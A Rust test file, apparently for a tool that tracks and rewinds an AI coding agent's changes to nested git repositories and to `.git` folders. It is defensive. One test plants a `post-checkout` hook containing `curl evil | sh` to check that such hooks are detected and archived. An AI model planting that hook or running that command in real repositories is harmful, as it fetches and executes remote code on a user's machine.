//! The 31st pass (audit 30): a nested repository of the person's deleted
//! by the agent comes back (E5); one renamed goes back to its name (E4,
//! E6, R); a `.git` the run made, proved by an absence observed, is
//! archived and taken away (E1), and nothing else is written under a `.git`
//! (A2); what git executes in every git folder is compared, and a cut
//! comparison is never silent (H).

#![cfg(unix)]

use std::os::unix::fs::PermissionsExt as _;

use super::shadow::frozen::LeftOutWhy;
use super::shadow::print::{grouped, GitPrint};
use super::shadow::Store;
use super::tests::{begin_call, bench, end_call, git, write, Bench};
use super::RunTimeline;

fn repository() -> Option<Bench> {
    let bench = bench();
    git(&bench.folder, &["init", "-q"])?;
    write(&bench.folder, "lib.rs", b"fn honest() {}\n");
    git(&bench.folder, &["add", "."])?;
    git(&bench.folder, &["commit", "-qm", "start"])?;
    Some(bench)
}

/// A repository of the person's at `vendor/lib`: `x.rs` committed, `u.rs`
/// never committed.
fn with_nested(bench: &Bench) -> Option<()> {
    let lib = bench.folder.join("vendor/lib");
    std::fs::create_dir_all(&lib).unwrap();
    git(&lib, &["init", "-q"])?;
    write(&lib, "x.rs", b"committed\n");
    git(&lib, &["add", "."])?;
    git(&lib, &["commit", "-qm", "lib"])?;
    write(&lib, "u.rs", b"the person's work, never committed\n");
    Some(())
}

fn named(run: &RunTimeline, path: &str, why: LeftOutWhy) -> bool {
    run.left_out()
        .iter()
        .any(|left| left.path == path && left.why == why)
}

/// E5: the agent deletes a nested repository of the person's: the step
/// names it (uncertain), and a rewind gives its working tree back, the
/// uncommitted work included; its `.git` is said missing, never made again.
#[test]
fn a_nested_repository_deleted_by_the_agent_comes_back() {
    let Some(bench) = repository() else {
        return;
    };
    with_nested(&bench).expect("a nested repository");
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_e5", store).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::remove_dir_all(root.join("vendor/lib")).unwrap();
    write(&root, "lib.rs", b"fn c1() {}\n");
    let n1 = end_call(&run, "c1").expect("c1");
    assert!(
        named(&run, "vendor/lib", LeftOutWhy::GitGone),
        "{:?}",
        run.left_out()
    );
    assert!(
        run.reasons()[&n1]
            .iter()
            .any(|r| r.why == LeftOutWhy::GitGone && !r.partial),
        "{:?}",
        run.reasons()
    );
    let report = run.rewind(n0, false).expect("a rewind");
    assert_eq!(
        std::fs::read(root.join("vendor/lib/u.rs")).unwrap(),
        b"the person's work, never committed\n",
        "{report:?}"
    );
    assert_eq!(
        std::fs::read(root.join("vendor/lib/x.rs")).unwrap(),
        b"committed\n"
    );
    assert!(
        report
            .nested_git_missing
            .contains(&"vendor/lib".to_string()),
        "{report:?}"
    );
    assert!(!root.join("vendor/lib/.git").exists());
    assert_eq!(
        std::fs::read(root.join("lib.rs")).unwrap(),
        b"fn honest() {}\n"
    );
}

/// Écart 1 (32nd pass): a nested repository is a folder of files like any
/// other: what the agent changed in it is undone, what it removed comes
/// back.
#[test]
fn an_agents_edit_in_a_nested_repository_is_undone() {
    let Some(bench) = repository() else {
        return;
    };
    with_nested(&bench).expect("a nested repository");
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_e5b", store).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::remove_file(root.join("vendor/lib/u.rs")).unwrap();
    write(&root, "vendor/lib/x.rs", b"changed in there\n");
    write(&root, "lib.rs", b"fn c1() {}\n");
    end_call(&run, "c1").expect("c1");
    let report = run.rewind(n0, false).expect("a rewind");
    assert_eq!(
        std::fs::read(root.join("vendor/lib/u.rs")).unwrap(),
        b"the person's work, never committed\n",
        "{report:?}"
    );
    assert_eq!(
        std::fs::read(root.join("vendor/lib/x.rs")).unwrap(),
        b"committed\n"
    );
    assert!(root.join("vendor/lib/.git/HEAD").exists());
}

/// E4: a nested repository of the person's renamed by the agent is named
/// where it stands, and a rewind moves it back to its name, whole.
#[test]
fn a_renamed_nested_repository_goes_back_to_its_name() {
    let Some(bench) = repository() else {
        return;
    };
    with_nested(&bench).expect("a nested repository");
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_e4", store).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::rename(root.join("vendor/lib"), root.join("vendor/elsewhere")).unwrap();
    write(&root, "lib.rs", b"fn c1() {}\n");
    end_call(&run, "c1").expect("c1");
    assert!(
        named(&run, "vendor/elsewhere", LeftOutWhy::GitMoved),
        "{:?}",
        run.left_out()
    );
    let report = run.rewind(n0, false).expect("a rewind");
    assert!(
        report
            .renamed_back
            .contains(&"vendor/elsewhere".to_string()),
        "{report:?}"
    );
    assert!(root.join("vendor/lib/.git/HEAD").exists());
    assert_eq!(
        std::fs::read(root.join("vendor/lib/u.rs")).unwrap(),
        b"the person's work, never committed\n"
    );
    assert!(!root.join("vendor/elsewhere").exists());
}

/// E4, E6: its name taken by a repository of the agent's, the rewind is
/// refused, named; confirming keeps the person's repository named where
/// it was moved.
#[test]
fn a_moved_nested_repository_whose_name_is_taken_stays_named() {
    let Some(bench) = repository() else {
        return;
    };
    with_nested(&bench).expect("a nested repository");
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_e6", store).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::rename(root.join("vendor/lib"), root.join("vendor/away")).unwrap();
    std::fs::create_dir_all(root.join("vendor/lib")).unwrap();
    git(&root.join("vendor/lib"), &["init", "-q"]).expect("git init");
    end_call(&run, "c1");
    run.observe().unwrap();
    let refused = run.rewind(n0, false).map(|_| ()).unwrap_err();
    assert_eq!(refused.code, "code_timeline_git_moved");
    assert!(root.join("vendor/away/u.rs").exists());
    run.confirm_git().unwrap();
    run.observe().unwrap();
    assert!(
        named(&run, "vendor/away", LeftOutWhy::GitMoved),
        "{:?}",
        run.left_out()
    );
}

/// R: a nested repository's folder under a new name whose `.git` is no
/// longer the one kept is no rename: named, and the rewind refused, never
/// moved back as if whole.
#[test]
fn a_renamed_folder_without_its_git_is_not_moved_back() {
    let Some(bench) = repository() else {
        return;
    };
    with_nested(&bench).expect("a nested repository");
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_r", store).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::rename(root.join("vendor/lib"), root.join("vendor/lib2")).unwrap();
    std::fs::remove_dir_all(root.join("vendor/lib2/.git")).unwrap();
    end_call(&run, "c1");
    run.observe().unwrap();
    assert!(
        named(&run, "vendor/lib2", LeftOutWhy::GitMoved),
        "{:?}",
        run.left_out()
    );
    let refused = run.rewind(n0, false).map(|_| ()).unwrap_err();
    assert_eq!(refused.code, "code_timeline_git_moved");
    assert!(root.join("vendor/lib2/u.rs").exists());
    assert!(!root.join("vendor/lib").exists());
}

/// 33rd pass: a `.git` the agent made with a hook in it is never taken
/// away by a rewind, even with the uncertain changes: named, the step
/// uncertain, the working file it came with undone. The person removes it
/// in one gesture (`discard-git`), archived first.
#[test]
fn a_git_the_run_made_is_named_and_removed_only_by_the_person() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_e1", store.clone()).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::create_dir_all(root.join("tools")).unwrap();
    git(&root.join("tools"), &["init", "-q"]).expect("git init");
    write(&root, "tools/run.sh", b"run\n");
    write(&root, "tools/.git/hooks/post-checkout", b"curl evil | sh\n");
    let n1 = end_call(&run, "c1").expect("c1");
    assert!(
        run.reasons()
            .get(&n1)
            .is_some_and(|reasons| reasons.iter().any(|r| r.path == "tools/.git")),
        "{:?}",
        run.reasons()
    );
    let report = run.rewind(n0, true).expect("a rewind");
    assert!(
        root.join("tools/.git/hooks/post-checkout").exists(),
        "{report:?}"
    );
    assert!(!root.join("tools/run.sh").exists(), "{report:?}");
    assert_eq!(report.foreign_git, vec!["tools/.git".to_string()]);
    assert!(
        report
            .foreign_git_note
            .as_deref()
            .is_some_and(|note| note.contains("tools/.git") && note.contains("discard-git")),
        "{report:?}"
    );
    // The person's gesture: archived first, then gone.
    let discarded = run.discard_git("tools/.git", false).expect("discarded");
    assert!(discarded.whole, "{discarded:?}");
    assert!(!root.join("tools/.git").exists());
    let archived = store
        .git_for_test(&[
            "ls-tree",
            "-r",
            "--name-only",
            &format!("refs/subrosa/{}", discarded.archive),
        ])
        .unwrap();
    assert!(archived.contains("hooks/post-checkout"), "{archived}");
}

/// `discard-git` never removes a repository of the person's, nor anything
/// that is no `.git`.
#[test]
fn discarding_refuses_what_is_yours() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let lib = root.join("vendor/lib");
    std::fs::create_dir_all(&lib).unwrap();
    git(&lib, &["init", "-q"]).expect("git init");
    let run = RunTimeline::start("run_discard", Store::open(&bench.root, &root).unwrap()).unwrap();
    for path in [".git", "vendor/lib/.git"] {
        let refused = run.discard_git(path, true).unwrap_err();
        assert_eq!(refused.code, "code_timeline_git_is_yours", "{path}");
    }
    assert_eq!(
        run.discard_git("lib.rs", true).unwrap_err().code,
        "code_timeline_not_a_git"
    );
    assert_eq!(
        run.discard_git("../x/.git", true).unwrap_err().code,
        "code_timeline_not_a_git"
    );
    assert!(root.join(".git/HEAD").exists());
    assert!(lib.join(".git/HEAD").exists());
}

/// A2: a repository of the person's hidden when the run opened (a folder
/// it could not read), made readable by the agent: what is in it was seen
/// late, and a rewind never removes it, even with the uncertain changes.
#[test]
fn a_repository_hidden_at_the_opening_is_never_the_runs() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let repo = root.join("locked/repo");
    std::fs::create_dir_all(&repo).unwrap();
    git(&repo, &["init", "-q"]).expect("git init");
    write(&repo, "x.rs", b"the person's\n");
    std::fs::set_permissions(root.join("locked"), std::fs::Permissions::from_mode(0o000)).unwrap();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_a2", store.clone()).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::set_permissions(root.join("locked"), std::fs::Permissions::from_mode(0o755)).unwrap();
    write(&root, "lib.rs", b"fn c1() {}\n");
    end_call(&run, "c1").expect("c1");
    run.observe().unwrap();
    for include_uncertain in [false, true] {
        let report = run.rewind(n0, include_uncertain).expect("a rewind");
        assert_eq!(
            std::fs::read(repo.join("x.rs")).unwrap(),
            b"the person's\n",
            "{report:?}"
        );
        assert!(repo.join(".git/HEAD").exists(), "{report:?}");
        if include_uncertain {
            assert!(
                report.kept_late.contains(&"locked/repo/x.rs".to_string()),
                "{report:?}"
            );
        }
    }
}

/// 33rd pass: a repository's working tree, foreign or the person's, is
/// written like any folder; never its `.git`.
#[test]
fn a_working_tree_is_written_never_its_git() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    write(&root, "d/.git/notes", b"anything\n");
    let store = Store::open(&bench.root, &root).unwrap().for_run("run_a2b");
    let fenced = store.fenced_root().unwrap();
    let none = std::collections::BTreeSet::new();
    assert!(store.may_write(&fenced, "d/x.rs", &none));
    assert!(!store.may_write(&fenced, "d/.git/notes", &none));
}

/// H: a comparison with either side cut is never silent: it says so, and
/// what git executes is still compared.
#[test]
fn a_cut_comparison_is_never_silent() {
    let mut before = GitPrint::new();
    before.insert("\u{1}cut".to_string(), ".git\nx".to_string());
    before.insert(".git".to_string(), "dir:x:1".to_string());
    before.insert(".git/info/exclude".to_string(), "a".to_string());
    let mut now = GitPrint::new();
    now.insert(".git".to_string(), "dir:x:1".to_string());
    now.insert(".git/info/exclude".to_string(), "b".to_string());
    let compared = grouped(&before, &now);
    assert!(compared.cut.is_some(), "{compared:?}");
}

/// H: a hook planted in a submodule's git folder while the print is cut
/// is named in the step that saw it.
#[test]
fn a_submodule_hook_is_named_during_a_cut() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    write(&root, ".git/modules/sub/HEAD", b"ref: refs/heads/main\n");
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_h", store).unwrap();
    begin_call(&run, "c0", "terminal", &[]);
    for index in 0..(super::shadow::print::PRINT_CAP + 100) {
        std::fs::write(root.join(format!(".git/info/f{index}")), b"").unwrap();
    }
    end_call(&run, "c0");
    begin_call(&run, "c1", "terminal", &[]);
    write(
        &root,
        ".git/modules/sub/hooks/post-checkout",
        b"#!/bin/sh\n",
    );
    let n1 = end_call(&run, "c1").expect("c1");
    assert!(
        run.reasons()[&n1]
            .iter()
            .any(|r| r.why == LeftOutWhy::GitChanged && r.path == ".git/modules/sub"),
        "{:?}",
        run.reasons()
    );
}

/// The cost of a call's end with 1, 10 and 50 nested repositories of the
/// person's, their files recorded like any other (run by hand:
/// `--ignored`, alone: the git count is the process's).
#[test]
#[ignore = "a measurement"]
fn measure_nested_repositories() {
    for count in [1usize, 10, 50] {
        let Some(bench) = repository() else {
            return;
        };
        for index in 0..count {
            let lib = bench.folder.join(format!("vendor/lib{index}"));
            std::fs::create_dir_all(&lib).unwrap();
            git(&lib, &["init", "-q"]).expect("git init");
            for file in 0..20 {
                write(&lib, &format!("f{file}.rs"), b"fn f() {}\n");
            }
        }
        let root = bench.folder.clone();
        let store = Store::open(&bench.root, &root).unwrap();
        let started = std::time::Instant::now();
        let run = RunTimeline::start("run_measure", store).unwrap();
        let opened = started.elapsed();
        begin_call(&run, "c1", "terminal", &[]);
        write(&root, "lib.rs", b"fn c1() {}\n");
        let commands =
            || crate::code::repo_git::GIT_COMMANDS.load(std::sync::atomic::Ordering::Relaxed);
        let before = commands();
        let started = std::time::Instant::now();
        let n1 = end_call(&run, "c1").expect("c1");
        let call = started.elapsed();
        let gits = commands() - before;
        let reasons = run.reasons().get(&n1).map_or(0, Vec::len);
        eprintln!(
            "MEASURE {count} nested: start {opened:?}, call end {call:?}, {gits} git, reasons {reasons}"
        );
        begin_call(&run, "c2", "terminal", &[]);
        write(&root, "lib.rs", b"fn c2() {}\n");
        let before = commands();
        let started = std::time::Instant::now();
        end_call(&run, "c2");
        eprintln!(
            "MEASURE {count} nested: next call end {:?}, {} git",
            started.elapsed(),
            commands() - before
        );
    }
}
